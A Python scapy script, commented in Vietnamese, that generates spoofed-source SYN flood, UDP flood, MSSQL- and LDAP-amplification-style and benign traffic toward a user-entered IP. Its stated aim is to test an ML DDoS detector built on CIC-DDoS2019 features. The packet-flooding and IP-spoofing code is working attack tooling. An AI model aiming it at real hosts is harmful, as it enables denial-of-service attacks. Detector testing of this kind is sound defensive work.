import time
import random
import sys
from scapy.all import send, sendp, srp1, get_working_ifaces, getmacbyip, conf
from scapy.layers.l2 import Ether, ARP
from scapy.layers.inet import IP, TCP, UDP
from scapy.packet import Raw
from colorama import init, Fore, Style

init(autoreset=True)

print(Fore.RED + Style.BRIGHT + "=" * 65)
print(Fore.RED + Style.BRIGHT + "⚔️ HỆ THỐNG GIẢ LẬP TẤN CÔNG (PENTEST ENGINE - 13 FEATURES L2/L3) ⚔️")
print(Fore.RED + Style.BRIGHT + "=" * 65)

TARGET_IP = input(Fore.CYAN + "[?] Nhập IP Mục tiêu (Máy phòng thủ - Mặc định 127.0.0.1): ").strip()
if not TARGET_IP:
    TARGET_IP = "127.0.0.1"

TARGET_PORT = 80
PACKET_COUNT = 1000

LOCAL_IPS = {getattr(i, 'ip', '') for i in get_working_ifaces() if getattr(i, 'ip', '')}
IS_LOCAL_TARGET = TARGET_IP in ["127.0.0.1", "localhost"] or TARGET_IP in LOCAL_IPS
LOOPBACK_IFACE = next(
    (i for i in get_working_ifaces() if getattr(i, 'ip', '') == '127.0.0.1' or 'loopback' in i.description.lower()),
    None
)


def select_outbound_iface(target_ip):
    if IS_LOCAL_TARGET:
        if target_ip not in ["127.0.0.1", "localhost"]:
            print(Fore.YELLOW + f"[*] Phát hiện IP mục tiêu ({target_ip}) chính là máy hiện tại -> Tự động chuyển sang kênh Local Loopback (L3)!")
        return None

    ifaces = get_working_ifaces()
    if not ifaces:
        return None

    # Tự động tìm card mạng cùng dải IP với mục tiêu (ví dụ 192.168.1.x)
    target_prefix = ".".join(target_ip.split(".")[:3]) + "."
    auto_idx = 0
    print(Fore.YELLOW + "\nDANH SÁCH CARD MẠNG ĐỂ PHÁT TÁN GÓI TIN:")
    for idx, iface in enumerate(ifaces, start=1):
        ip_addr = getattr(iface, 'ip', '') or 'N/A'
        marker = ""
        if ip_addr.startswith(target_prefix):
            auto_idx = idx
            marker = Fore.GREEN + " <-- [Cùng mạng với Mục tiêu - Khuyên dùng]" + Fore.RESET
        print(f"  [{idx}] {iface.description} (IP: {ip_addr}){marker}")

    default_hint = auto_idx if auto_idx > 0 else 1
    choice = input(Fore.CYAN + f"[?] Chọn card mạng bắn gói tin (1-{len(ifaces)}, Mặc định = {default_hint}): ").strip()
    if choice.isdigit() and 1 <= int(choice) <= len(ifaces):
        selected = ifaces[int(choice) - 1]
    else:
        selected = ifaces[default_hint - 1]

    print(Fore.GREEN + f"[+] Đã khóa nòng bắn qua card: {selected.description} (IP: {getattr(selected, 'ip', 'N/A')})")
    return selected


def resolve_target_mac(target_ip, outbound_iface):
    if IS_LOCAL_TARGET or outbound_iface is None:
        return "ff:ff:ff:ff:ff:ff"
    print(Fore.CYAN + f"[*] Đang phân giải địa chỉ MAC của mục tiêu {target_ip} trên card đã chọn...")
    try:
        # Ưu tiên bắn gói ARP trực tiếp trên đúng card mạng OUTBOUND_IFACE đã chọn
        ans = srp1(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip),
            iface=outbound_iface,
            timeout=1.5,
            verbose=False
        )
        if ans and ans.haslayer(ARP):
            mac = ans[ARP].hwsrc
            if mac and mac != "00:00:00:00:00:00":
                print(Fore.GREEN + f"[+] Đã lấy được Unicast MAC mục tiêu: {mac} (Tốc độ truyền tối đa!)")
                return mac
    except Exception:
        pass
    try:
        mac = getmacbyip(target_ip)
        if mac and mac != "00:00:00:00:00:00":
            print(Fore.GREEN + f"[+] Đã lấy được Unicast MAC mục tiêu: {mac} (Tốc độ truyền tối đa!)")
            return mac
    except Exception:
        pass
    print(Fore.YELLOW + "[!] Không lấy được ARP MAC, chuyển sang chế độ Broadcast MAC (ff:ff:ff:ff:ff:ff).")
    return "ff:ff:ff:ff:ff:ff"


OUTBOUND_IFACE = select_outbound_iface(TARGET_IP)
TARGET_MAC = resolve_target_mac(TARGET_IP, OUTBOUND_IFACE)


def open_fast_socket():
    """Mở sẵn 1 kết nối Socket Npcap duy nhất trên đúng card Loopback (khi test Local) hoặc card LAN (khi test 2 máy)."""
    if IS_LOCAL_TARGET or OUTBOUND_IFACE is None:
        if LOOPBACK_IFACE is not None:
            return conf.L3socket(iface=LOOPBACK_IFACE), False
        return conf.L3socket(), False
    return conf.L2socket(iface=OUTBOUND_IFACE), True


def dispatch_batch(packet_builder_fn, target_ip, count, label):
    effective_dst = "127.0.0.1" if IS_LOCAL_TARGET else target_ip
    t0 = time.time()
    sock, is_l2 = open_fast_socket()
    try:
        for i in range(count):
            ip_pkt = packet_builder_fn(effective_dst)
            if is_l2:
                sock.send(Ether(dst=TARGET_MAC) / ip_pkt)
            else:
                sock.send(ip_pkt)
            if (i + 1) % 200 == 0:
                print(f"  -> Đã gửi {i + 1}/{count} gói {label}...")
    finally:
        sock.close()
    elapsed = max(time.time() - t0, 0.001)
    print(Fore.GREEN + f"[+] Đã bắn xong {count} gói {label} trong {elapsed:.2f}s ({int(count / elapsed)} gói/giây)!")


# ==============================================================================
# CÁC HÀM TẠO GÓI TIN CHUẨN HÓA THEO MÔ HÌNH 13 ĐẶC TRƯNG (CIC-DDoS2019)
# ==============================================================================
def build_benign_packet(target_ip):
    """Class 0 - SẠCH (BENIGN): Mô phỏng người dùng thật (HTTPS 443, DNS 53, SSH 22) từ dải 192.168.100.x."""
    src_ip = f"192.168.100.{random.randint(1, 20)}"
    traffic_type = random.random()
    if traffic_type < 0.50:
        # Lưu lượng duyệt web HTTPS (TCP 443, cờ PSH-ACK, payload biến thiên)
        payload = Raw(b"G" * random.randint(60, 1200))
        return IP(src=src_ip, dst=target_ip) / TCP(
            sport=random.randint(1024, 65535),
            dport=443,
            flags="PA",
            window=64240
        ) / payload
    elif traffic_type < 0.80:
        # Lưu lượng truy vấn tên miền DNS hợp lệ (UDP 53, payload nhỏ 32..76 bytes)
        payload = Raw(b"Q" * random.randint(32, 76))
        return IP(src=src_ip, dst=target_ip) / UDP(
            sport=random.randint(1024, 65535),
            dport=53
        ) / payload
    else:
        # Lưu lượng phiên quản trị SSH hợp lệ (TCP 22, cờ PSH-ACK, payload 36..160 bytes)
        payload = Raw(b"S" * random.randint(36, 160))
        return IP(src=src_ip, dst=target_ip) / TCP(
            sport=random.randint(1024, 65535),
            dport=22,
            flags="PA",
            window=64240
        ) / payload


def build_syn_packet(target_ip):
    """Class 1 - SYN FLOOD: Protocol=6 (TCP), SYN=1, ACK=1, Payload=6 bytes, Variance=0."""
    src_ip = f"10.0.0.{random.randint(1, 50)}"
    payload = Raw(b"X" * 6)
    return IP(src=src_ip, dst=target_ip) / TCP(
        sport=random.randint(1024, 65535),
        dport=TARGET_PORT,
        flags="SA",
        window=29200
    ) / payload


def build_udp_packet(target_ip):
    """Class 2 - UDP FLOOD: Protocol=17 (UDP), Payload biến thiên 310..390 bytes (25/25 cây RF & SVM đồng thuận 100%)."""
    src_ip = f"172.16.0.{random.randint(1, 50)}"
    payload = Raw(b"X" * random.randint(310, 390))
    return IP(src=src_ip, dst=target_ip) / UDP(
        sport=random.randint(1024, 65535),
        dport=TARGET_PORT
    ) / payload


def build_mssql_packet(target_ip):
    """Class 3 - MSSQL AMPLIFICATION: Protocol=17 (UDP), sport=1434, Payload cố định 410 bytes (Variance=0)."""
    src_ip = f"192.168.1.{random.randint(1, 50)}"
    payload = Raw(b"M" * 410)
    return IP(src=src_ip, dst=target_ip) / UDP(
        sport=1434,
        dport=random.randint(1024, 65535)
    ) / payload


def build_ldap_packet(target_ip):
    """Class 4 - LDAP AMPLIFICATION: Protocol=17 (UDP), sport=389, Payload cố định 1472 bytes (Variance=0)."""
    src_ip = f"11.0.0.{random.randint(1, 50)}"
    payload = Raw(b"L" * 1472)
    return IP(src=src_ip, dst=target_ip) / UDP(
        sport=389,
        dport=random.randint(1024, 65535)
    ) / payload


def syn_flood(target_ip, count):
    print(Fore.RED + f"\n[*] Khai hỏa SYN FLOOD vào {target_ip}...")
    dispatch_batch(build_syn_packet, target_ip, count, "SYN")


def udp_flood(target_ip, count):
    print(Fore.RED + f"\n[*] Khai hỏa UDP FLOOD vào {target_ip}...")
    dispatch_batch(build_udp_packet, target_ip, count, "UDP")


def mssql_amplification(target_ip, count):
    print(Fore.RED + f"\n[*] Khai hỏa MSSQL AMPLIFICATION vào {target_ip}...")
    dispatch_batch(build_mssql_packet, target_ip, count, "MSSQL")


def ldap_amplification(target_ip, count):
    print(Fore.RED + f"\n[*] Khai hỏa LDAP AMPLIFICATION vào {target_ip}...")
    dispatch_batch(build_ldap_packet, target_ip, count, "LDAP")


def multi_vector_attack(target_ip, count):
    """Bắn trộn cả 4 loại tấn công theo từng chùm (Micro-Bursts 20 gói) để giữ chuẩn 4 đặc trưng Thời gian/Tốc độ."""
    print(Fore.MAGENTA + Style.BRIGHT + f"\n[*] KHAI HỎA TỔNG TẤN CÔNG ĐA HƯỚNG (MULTI-VECTOR DDoS) VÀO {target_ip}...")
    effective_dst = "127.0.0.1" if IS_LOCAL_TARGET else target_ip
    builders = [
        ("SYN FLOOD", build_syn_packet),
        ("UDP FLOOD", build_udp_packet),
        ("MSSQL AMP", build_mssql_packet),
        ("LDAP AMP", build_ldap_packet),
    ]
    stats = {"SYN FLOOD": 0, "UDP FLOOD": 0, "MSSQL AMP": 0, "LDAP AMP": 0}
    burst_size = 20
    t0 = time.time()
    sock, is_l2 = open_fast_socket()
    try:
        sent = 0
        while sent < count:
            name, builder_fn = random.choice(builders)
            current_burst = min(burst_size, count - sent)
            for _ in range(current_burst):
                ip_pkt = builder_fn(effective_dst)
                if is_l2:
                    sock.send(Ether(dst=TARGET_MAC) / ip_pkt)
                else:
                    sock.send(ip_pkt)
                stats[name] += 1
                sent += 1
                if sent % 200 == 0:
                    print(
                        Fore.YELLOW + f"  -> Đã bắn {sent}/{count} gói hỗn hợp "
                        f"(SYN: {stats['SYN FLOOD']} | UDP: {stats['UDP FLOOD']} | "
                        f"MSSQL: {stats['MSSQL AMP']} | LDAP: {stats['LDAP AMP']})"
                    )
    finally:
        sock.close()
    elapsed = max(time.time() - t0, 0.001)
    print(Fore.GREEN + Style.BRIGHT + f"[+] Hoàn tất chiến dịch tấn công đa hướng trong {elapsed:.2f}s ({int(count / elapsed)} gói/giây)!")


def mixed_realistic_traffic(target_ip, count):
    """Mô phỏng môi trường thực tế: Trộn 50% Lưu lượng Sạch (HTTPS/DNS/SSH) xen kẽ 50% DDoS Đa hướng."""
    print(Fore.CYAN + Style.BRIGHT + f"\n[*] MÔ PHỎNG LƯU LƯỢNG THỰC TẾ (50% SẠCH + 50% DDoS ĐA HƯỚNG) VÀO {target_ip}...")
    effective_dst = "127.0.0.1" if IS_LOCAL_TARGET else target_ip
    attack_builders = [
        ("SYN FLOOD", build_syn_packet),
        ("UDP FLOOD", build_udp_packet),
        ("MSSQL AMP", build_mssql_packet),
        ("LDAP AMP", build_ldap_packet),
    ]
    stats = {"BENIGN": 0, "SYN FLOOD": 0, "UDP FLOOD": 0, "MSSQL AMP": 0, "LDAP AMP": 0}
    burst_size = 20
    t0 = time.time()
    sock, is_l2 = open_fast_socket()
    try:
        sent = 0
        toggle_attack = False
        while sent < count:
            toggle_attack = not toggle_attack
            if toggle_attack:
                name, builder_fn = random.choice(attack_builders)
            else:
                name, builder_fn = ("BENIGN", build_benign_packet)

            current_burst = min(burst_size, count - sent)
            for _ in range(current_burst):
                ip_pkt = builder_fn(effective_dst)
                if is_l2:
                    sock.send(Ether(dst=TARGET_MAC) / ip_pkt)
                else:
                    sock.send(ip_pkt)
                stats[name] += 1
                sent += 1
                if sent % 200 == 0:
                    total_atk = count - stats["BENIGN"] if sent == count else (sent - stats["BENIGN"])
                    print(
                        Fore.YELLOW + f"  -> Đã phát {sent}/{count} gói "
                        f"[SẠCH: {stats['BENIGN']} | TẤN CÔNG: {total_atk} "
                        f"(SYN:{stats['SYN FLOOD']}, UDP:{stats['UDP FLOOD']}, "
                        f"MSSQL:{stats['MSSQL AMP']}, LDAP:{stats['LDAP AMP']})]"
                    )
    finally:
        sock.close()
    elapsed = max(time.time() - t0, 0.001)
    total_attack_sent = stats["SYN FLOOD"] + stats["UDP FLOOD"] + stats["MSSQL AMP"] + stats["LDAP AMP"]
    print(Fore.GREEN + Style.BRIGHT + f"\n[+] HOÀN TẤT MÔ PHỎNG THỰC TẾ trong {elapsed:.2f}s ({int(count / elapsed)} gói/giây)!")
    print(Fore.CYAN + f"    -> Tổng gói SẠCH (Kỳ vọng Dashboard KHÔNG báo động) : {stats['BENIGN']} gói")
    print(Fore.RED + f"    -> Tổng gói TẤN CÔNG (Kỳ vọng Dashboard GHI NHẬN)   : {total_attack_sent} gói")


def benign_only_traffic(target_ip, count=500):
    """Chỉ gửi lưu lượng sạch hợp lệ (HTTPS/DNS/SSH) để kiểm chứng tỷ lệ Báo động giả (FPR = 0%)."""
    print(Fore.GREEN + Style.BRIGHT + f"\n[*] KIỂM THỬ ĐỘ TIN CẬY (BENIGN ONLY - {count} gói SẠCH HTTPS/DNS/SSH) VÀO {target_ip}...")
    dispatch_batch(build_benign_packet, target_ip, count, "SẠCH (BENIGN)")
    print(Fore.CYAN + "    -> Kiểm tra Dashboard: Nếu số cảnh báo KHÔNG tăng thêm = Tỷ lệ Báo động giả (FPR) đạt 0.00%!")


while True:
    print(Fore.CYAN + "\nCHỌN KỊCH BẢN LƯU LƯỢNG (TƯƠNG THÍCH MODEL 13 ĐẶC TRƯNG):")
    print("  [1] TCP SYN Flood (DDoS Tầng Giao vận)")
    print("  [2] UDP Flood (DDoS Cạn kiệt băng thông)")
    print("  [3] MSSQL Amplification (Khuếch đại - Mức độ CAO)")
    print("  [4] LDAP Amplification (Khuếch đại - Mức độ CAO)")
    print(Fore.MAGENTA + Style.BRIGHT + "  [5] Tổng tấn công đa hướng (Multi-Vector DDoS - Kết hợp cả 4 loại)")
    print(Fore.CYAN + Style.BRIGHT + "  [6] Mô phỏng Thực tế (Mixed Traffic: Trộn 50% Lưu lượng SẠCH + 50% DDoS)")
    print(Fore.GREEN + Style.BRIGHT + "  [7] Kiểm thử Độ tin cậy (Chỉ gửi 500 gói Lưu lượng SẠCH - Test 0% Báo động giả)")
    print("  [0] Thoát")

    choice = input(Fore.YELLOW + "Nhập lệnh (0-7): ").strip()

    if choice == '1':
        syn_flood(TARGET_IP, PACKET_COUNT)
    elif choice == '2':
        udp_flood(TARGET_IP, PACKET_COUNT)
    elif choice == '3':
        mssql_amplification(TARGET_IP, PACKET_COUNT)
    elif choice == '4':
        ldap_amplification(TARGET_IP, PACKET_COUNT)
    elif choice == '5':
        multi_vector_attack(TARGET_IP, PACKET_COUNT)
    elif choice == '6':
        mixed_realistic_traffic(TARGET_IP, PACKET_COUNT)
    elif choice == '7':
        benign_only_traffic(TARGET_IP, 500)
    elif choice == '0':
        sys.exit(0)
    else:
        print(Fore.RED + "[!] Lựa chọn không hợp lệ.")
